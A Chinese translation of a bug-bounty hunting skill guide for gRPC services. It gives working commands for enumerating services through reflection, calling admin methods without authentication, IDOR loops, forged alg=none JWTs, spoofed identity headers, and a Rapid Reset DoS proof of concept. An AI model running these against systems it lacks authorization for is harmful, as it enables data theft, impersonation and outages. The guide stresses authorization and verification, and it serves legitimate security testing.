---
name: hunt-grpc
description: "Hunt gRPC vulnerabilities — server reflection enabled (enumerate all services/methods), missing authentication / metadata-stripping on internal endpoints, plaintext gRPC over HTTP/2, internal endpoint disclosure, proto file leakage, gRPC-Web/grpc-gateway transcoding injection, and HTTP/2 Rapid Reset DoS (CVE-2023-44487). Use when target exposes port 50051 / 443 / 8443 / 9090 with HTTP/2, when grpcurl/grpcui detects reflection, when an Envoy or grpc-gateway proxy is fronting a microservice, or when recon reveals a microservice architecture."
sources: hackerone_public, grpc_security_research, cert_cc_advisory
report_count: 1
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-grpc/SKILL.md](../../../../skills/hunt-grpc/SKILL.md)

# HUNT-GRPC：gRPC 安全

## 高价值目标

启用 gRPC 反射 = 无需源码即可枚举完整服务目录。最高价值的 gRPC 漏洞源于一种架构假设：某个服务是“内部的”——认证在边缘代理强制执行，后端信任任何到达它的调用者。一旦你直接到达后端（暴露端口、SSRF、代理绕过），这种信任就会崩塌。

**最高价值发现：**

- **生产环境启用反射**：`grpc.reflection.v1alpha.ServerReflection` / `grpc.reflection.v1.ServerReflection` 列出每个方法、消息和内部服务。枚举使能器，本身不是漏洞（见验证）。
- **内部服务缺少认证**：设计用于东西向微服务流量的服务暴露在外，没有 mTLS 也没有按方法的授权 → 直接调用特权方法。
- **仅边缘认证 / 元数据剥离**：代理对用户认证，但后端重新信任代理注入的头（`x-user-id`、`x-tenant-id`、`x-forwarded-*`）；如果你到达后端或能通过代理注入这些头，就能冒充任意租户。
- **明文 gRPC**：非标准端口上的 gRPC h2c（明文 HTTP/2）→ 凭据/元数据截获。
- **HTTP/2 Rapid Reset DoS（CVE-2023-44487）**：交错 HEADERS + 立即 RST_STREAM 帧绕过 `MAX_CONCURRENT_STREAMS` 计数 → 资源耗尽。**几乎没有项目将 DoS 纳入范围——在发送哪怕一次突发之前，先获得明确的书面授权。**

---

## 阶段 1 — 指纹识别与端口发现

```bash
# Common gRPC ports (50051 native; 443/8443 via TLS+ALPN h2; 9090/8080 h2c)
nmap -sV -p 50051,50052,443,9090,8080,8443,6565,9000 $TARGET 2>/dev/null | grep open

# ALPN must negotiate h2 — gRPC cannot run on HTTP/1.1
echo | openssl s_client -alpn h2 -connect $TARGET:443 2>/dev/null | grep -i "ALPN.*h2"

# Native-gRPC fingerprint: an HTTP/2 POST to a bogus method returns a grpc-status
# trailer (12 = UNIMPLEMENTED) even when the path is wrong — strong signal it's gRPC.
curl -s --http2-prior-knowledge -X POST "http://$TARGET:9090/x.Y/Z" \
  -H "content-type: application/grpc" -o /dev/null -D - | grep -i grpc-status

# TLS-fronted h2 (port 443): look for grpc-status trailer / grpc content-type
curl -s --http2 -X POST "https://$TARGET/grpc.health.v1.Health/Check" \
  -H "content-type: application/grpc-web+proto" -o /dev/null -D - | grep -i "grpc-status\|content-type"
```

存在 `grpc-status` trailer ⇒ 该端口后面是 gRPC 服务器（或 grpc-gateway/Envoy）。随机路径上的 `UNIMPLEMENTED` 是正常现象，仅确认传输层——不是发现项。

---

## 阶段 2 — 通过反射枚举服务

```bash
brew install grpcurl   # or: go install github.com/fullstorydev/grpcurl/cmd/grpcurl@latest

# List services — -plaintext for h2c, -insecure for self-signed TLS, plain for valid TLS
grpcurl -plaintext $TARGET:50051 list
grpcurl -insecure  $TARGET:443   list

# Typical output when reflection is on:
#   grpc.reflection.v1.ServerReflection
#   grpc.health.v1.Health
#   user.UserService
#   admin.AdminService
#   payment.PaymentService

# List + describe every method of each service
grpcurl -plaintext $TARGET:50051 list admin.AdminService
grpcurl -plaintext $TARGET:50051 describe admin.AdminService.DeleteUser
grpcurl -plaintext $TARGET:50051 describe .admin.DeleteUserRequest   # message schema

# Dump the whole catalog to triage interesting surfaces
for SVC in $(grpcurl -plaintext $TARGET:50051 list); do
  echo "== $SVC =="; grpcurl -plaintext $TARGET:50051 list "$SVC"
done | tee grpc-catalog.txt
grep -iE 'admin|internal|debug|secret|impersonate|exec|migrate|reset|delete' grpc-catalog.txt
```

**反射已禁用？** 如果你能猜出已知方法，仍可调用它们；或者从泄露的 `.proto`（阶段 5）重建描述符集，并用 `grpcurl -protoset bundle.bin ...` 传入。关闭反射是一种加固控制，而不是安全边界。

---

## 阶段 3 — 未认证调用方法（授权测试）

```bash
# Baseline: call a sensitive method with NO auth metadata
grpcurl -plaintext $TARGET:50051 -d '{}' admin.AdminService/ListUsers

# IDOR across an enumerable id field
for ID in 1 2 3 100 1000 1001; do
  echo "id=$ID"; grpcurl -plaintext $TARGET:50051 \
    -d "{\"user_id\": $ID}" user.UserService/GetUser 2>&1 | head -4
done
```

**解读 gRPC 状态码，而不仅仅是是否返回了字节（见验证）：**

- `OK` + 有内容的响应 → 方法在未认证情况下执行 → 发现项。
- `Unauthenticated (16)` / `PermissionDenied (7)` → 已执行授权；不是发现项。
- `Unimplemented (12)` → 路径错误 / 服务器上没有该方法。
- `InvalidArgument (3)` → 已到达并解析了你的输入 → 方法可调用；修正 payload 后重试。

---

## 阶段 4 — 认证 / 信任边界绕过

```bash
# (a) Forged bearer / alg=none JWT in the authorization metadata
grpcurl -plaintext $TARGET:50051 \
  -H "authorization: Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4iLCJzdWIiOiIxIn0." \
  -d '{}' admin.AdminService/GetConfig

# (b) Backend-trusts-proxy headers: many gRPC backends authenticate at Envoy and
#     then trust identity injected as metadata. If the edge does not STRIP these,
#     spoofing them = full impersonation. Test every plausible name:
for H in "x-user-id: 1" "x-authenticated-user: admin" "x-tenant-id: 0" \
         "x-internal-request: true" "x-forwarded-for: 127.0.0.1" \
         "x-envoy-internal: true" "grpc-internal-encoding-request: true"; do
  echo "== $H =="
  grpcurl -plaintext $TARGET:50051 -H "$H" -d '{}' internal.InternalService/GetSecrets 2>&1 | head -3
done

# (c) Binary metadata smuggling — keys ending in -bin are base64-decoded by the
#     server; some auth middlewares only inspect text metadata, missing -bin keys.
grpcurl -plaintext $TARGET:50051 -H "auth-token-bin: $(printf admin|base64)" \
  -d '{}' admin.AdminService/GetConfig
```

元数据剥离缺陷（b）是 gRPC 专属的王冠级漏洞：既要**直接向后端端口**发送伪造头来确认，也要**另行通过公共代理**确认——如果代理将你的 `x-user-id` 原样转发给后端，那么它对真实用户也可利用，而不仅仅是在被绕过的端口上。

---

## 阶段 5 — Proto 文件 / Schema 发现

```bash
# Proxies (Envoy/grpc-gateway) sometimes serve descriptors or swagger
for P in proto api/proto swagger.json openapiv2 service.swagger.json descriptor.pb; do
  S=$(curl -s -o /dev/null -w '%{http_code}' "https://$TARGET/$P")
  [ "$S" != 404 ] && echo "Found: /$P ($S)"
done

# Source/registry leakage of .proto definitions
gh search code --owner "$TARGET_ORG" 'syntax = "proto3"' --limit 20 2>/dev/null
gh search code --owner "$TARGET_ORG" 'service ' filename:.proto --limit 20 2>/dev/null

# Rebuild a descriptor set from leaked protos and drive the API without reflection
protoc --descriptor_set_out=bundle.bin --include_imports -I proto/ proto/*.proto
grpcurl -protoset bundle.bin -plaintext $TARGET:50051 list
```

Proto 泄露本身严重性低；其价值在于作为钥匙，解锁针对禁用反射目标的阶段 3–4。

---

## 阶段 6 — gRPC-Web / grpc-gateway / JSON 转码攻击

gRPC 几乎总是通过转码器到达浏览器：**Envoy `grpc_web`/`grpc_json_transcoder`**、**grpc-gateway**（REST↔gRPC）或 **Connect**。这些转换器是现实的外部攻击面，并且经常重新暴露内部方法。

```bash
# (a) grpc-gateway maps gRPC methods to REST. Reflection-derived method names often
#     map predictably — hit them over plain HTTP/JSON (no gRPC client needed):
curl -s -X POST "https://$TARGET/v1/admin/users:list" -H 'content-type: application/json' -d '{}'
curl -s -X POST "https://$TARGET/admin.AdminService/ListUsers" \
  -H 'content-type: application/json' -d '{}'    # default unannotated route

# (b) Build a real gRPC-Web length-prefixed frame instead of a hand-waved one.
#     Frame = 1-byte flag (0x00=data) + 4-byte big-endian length + protobuf payload.
#     Encode the message with protoscope so the bytes are correct:
#       protoscope -s <<<'1: 1'  > msg.bin          # field 1 (e.g. user_id) = 1
MSG=$(xxd -p msg.bin | tr -d '\n')
LEN=$(printf '%08x' $((${#MSG}/2)))                 # 4-byte length prefix
FRAME=$(printf '00%s%s' "$LEN" "$MSG")
echo "$FRAME" | xxd -r -p > frame.bin
curl -s "https://$TARGET/user.UserService/GetUser" \
  -H 'content-type: application/grpc-web+proto' -H 'x-grpc-web: 1' \
  --data-binary @frame.bin | xxd | head

# (c) grpc-web+json variant (Envoy/Connect) — no manual framing needed:
curl -s "https://$TARGET/user.UserService/GetUser" \
  -H 'content-type: application/grpc-web+json' -H 'x-grpc-web: 1' \
  -d '{"user_id": 1}'

# (d) Connect protocol (buf): plain JSON POST, unary, no framing:
curl -s "https://$TARGET/user.UserService/GetUser" \
  -H 'content-type: application/json' -H 'connect-protocol-version: 1' \
  -d '{"user_id": 1}'
```

为什么这很重要：面向浏览器的转码器通常转发到与内部 gRPC 平面相同的后端。如果转码路由暴露了 `AdminService`，或未能要求 gRPC 客户端本应发送的认证，你就有了一个真实、可外部访问的授权漏洞。确认每个转码路由以 `OK` 返回敏感数据，并验证未认证/低权限用户可访问它（不仅仅是从 mesh 内部）。

---

## 阶段 7 — HTTP/2 Rapid Reset DoS（CVE-2023-44487）

**授权闸门：** 绝大多数项目都将 DoS 排除在范围外。若没有明确、书面、限定范围的许可以及项目所有者同意的目标/时间窗口，不要运行此测试。不确定时跳到验证部分。

该攻击不是压力测试。它打开流（HEADERS）并在服务器完成之前立即取消它们（RST_STREAM），因此每个被取消的流都会瞬间释放一个 `MAX_CONCURRENT_STREAMS` 槽位，而服务器仍在为其耗费工作——客户端远远跑在并发上限前面。`h2load`/`ghz` 是吞吐量基准测试工具；**它们没有 rapid-reset 模式，也从不交错 HEADERS + 立即 RST_STREAM，因此无法测试此攻击。**

**正确的工具——真正发出该帧模式的作者认可 PoC：**

```bash
# CERT/CC + community tracking and PoCs for CVE-2023-44487:
#   https://kb.cert.org/vuls/id/421644
#   https://blog.cloudflare.com/technical-breakdown-http2-rapid-reset-ddos-attack/  (Cloudflare writeup)
# Go PoC that sends HEADERS then immediate RST_STREAM in a tight loop:
git clone https://github.com/secengjeff/rapidresetclient
cd rapidresetclient && go build -o rapidreset .
# Detection-only: a SHORT, low-count burst, with permission, then STOP:
./rapidreset --help    # confirm current flags first, then a SMALL authorized burst, e.g.:
# ./rapidreset -url https://$TARGET:443 -concurrency 1 -requests 20

# If you must roll your own, use the h2 framing layer (golang.org/x/net/http2)
# to write a HEADERS frame immediately followed by RST_STREAM(CANCEL) per stream id.
```

**不执行 DoS 的检测——推荐此方式：** 你唯一需要证明的是缓解措施是否存在。检查服务器 banner / 版本，以及它是否跟踪 reset 洪泛：

```bash
# Fingerprint the HTTP/2 implementation and version (patched versions are known):
curl -sI --http2 https://$TARGET/ | grep -i '^server:'
# nghttp2 >=1.57.0, Go net/http with the 2023-10 fix, Envoy >=1.27.1/1.26.5/1.25.10/1.24.11,
# grpc-go >=1.56.3/1.57.1/1.58.3 are mitigated. Version-match instead of flooding.
```

报告*版本确认的*缓解缺口，而不是基准测试变慢。“服务器在负载下变慢”不是 CVE-2023-44487 的证明——这会在缓慢/资源不足的服务器上产生误报，并在优雅节流 reset 的已修补服务器上产生漏报。

---

## 工具

```bash
grpcurl   # primary CLI client (list/describe/call, -protoset for reflection-off)
grpcui    # web UI for interactive exploration:  grpcui -plaintext $TARGET:50051
protoc + protoscope   # build/inspect raw protobuf and gRPC-Web frames (Phase 6)
buf       # lint/inspect proto, drive Connect endpoints
# DoS-only, AUTHORIZED engagements: secengjeff/rapidresetclient (true rapid-reset PoC).
#   NOTE: ghz and h2load are LOAD benchmarkers, NOT rapid-reset testers — do not
#   use them to "prove" CVE-2023-44487.
```

---

## 链对照表

| gRPC 发现项                                  | 链接到                                    | 影响                                         |
| -------------------------------------------- | ----------------------------------------- | -------------------------------------------- |
| 启用反射                                     | 枚举所有内部服务方法 + 消息               | 完整 API 目录泄露（使能器）                  |
| 管理方法无认证                               | 调用特权 RPC（`DeleteUser`、`GetConfig`） | 数据操纵 / 系统访问 — Critical               |
| 代理转发 `x-user-id`/`x-tenant-id` 未剥离    | 伪造身份元数据 → 跨租户冒充               | 租户隔离绕过 — Critical                      |
| 通过可枚举 id 字段的 IDOR                    | 在 `GetUser` 上迭代 `user_id`             | 大规模 PII 外带 — High                       |
| grpc-gateway / gRPC-Web 路由重新暴露内部 RPC | 未认证访问转码后的 REST/JSON 路径         | 可外部访问的授权绕过 — High/Critical         |
| 内部端口上的明文 h2c                         | MITM / 嗅探元数据（bearer token）         | 凭据截获 — High                              |
| `.proto` 泄露（仓库/swagger）                | 使用 `-protoset` 驱动禁用反射的目标       | 解锁阶段 3–4 — 单独为 Low，作为使能器为 High |

相关技能：**hunt-idor**（ID 枚举逻辑）、**hunt-api-misconfig**（请求消息中的 JWT alg=none / 批量赋值）、**hunt-auth-bypass**（边缘与后端信任边界）、**hunt-tls-network**（h2c/明文 + ALPN）、**cloud-iam-deep**（如果被调用的 RPC 返回云凭据）。

---

## 验证 — 误报纪律

gRPC 的失败模式在幼稚的 `grep` 看来像成功。在提交任何内容之前应用这些闸门。

1. **区分状态码，而非数字节。** 非空响应仍可能是错误帧。确认 `grpc-status` trailer 为 `0`（OK）。`Unauthenticated (16)` / `PermissionDenied (7)` 意味着认证生效——关闭该候选。`Unimplemented (12)` 意味着方法错误。用 `grpcurl -v` 重新运行并明确读取 trailer。

2. **反射 / 健康端点通常是有意公开的。** `grpc.reflection.*` 和 `grpc.health.v1.Health` 可访问本身属于**信息泄露（至多 Low/Medium）**——许多厂商按设计启用反射。不要将其报告为“缺少认证”，除非它泄露了非公开的服务目录。发现项是你随后能在未认证情况下调用的*敏感*服务，需在阶段 3 证明。

3. **区分“无认证”与“此方法不要求认证”。** 某些方法（健康检查、公开目录读取）合法地允许匿名。通过展示已认证与未认证的**状态差异**来证明漏洞：同一 RPC 在无凭据时返回其他用户/租户的私有数据，或变更型管理 RPC 被执行（重新读取已变更状态以确认副作用）。

4. **代理与后端可达性。** 仅通过 SSRF/端口扫描发现并直接访问内部 `:50051` 才能触达的漏洞是真实的，但其严重性取决于可达性。请明确说明外部攻击者如何到达它（暴露端口、SSRF 出站、代理透传）。对于元数据伪造，要证明公共代理转发了伪造头——而不仅仅是被绕过的后端端口。

5. **任何盲测都需要 OOB / Collaborator。** 如果 RPC 接受 URL/主机参数（webhook、导入、渲染），它就是 SSRF 候选：将其指向带唯一子域名的 Burp Collaborator payload，并在声称 SSRF 前确认 DNS+HTTP 交互。无交互 = 无 SSRF。交接给 **hunt-ssrf**。

6. **DoS 受授权闸门约束且可通过版本验证。** 绝不依据基准测试“变慢”提交 CVE-2023-44487。要么 (a) 从 `server:` banner 匹配未修补的 HTTP/2 栈版本，要么 (b) 仅在明确书面授权且约定时间窗口下演示 reset 洪泛——然后立即停止。响应变慢不是证明。

**严重性指南（上述闸门通过后）：**

- 敏感/管理 RPC 可在无认证下调用，副作用已证明 → **Critical**
- 代理转发的元数据伪造 → 跨租户冒充 → **Critical**
- 通过可枚举 RPC 的 IDOR / 大规模 PII → **High**
- 内部服务可从外部访问（转码器或开放端口）→ **High**
- 泄露 bearer 元数据的明文 h2c → **High**
- 启用反射并暴露非公开目录 → **Medium**（使能器）
- Proto/描述符泄露，无可调用的敏感方法 → **Low**
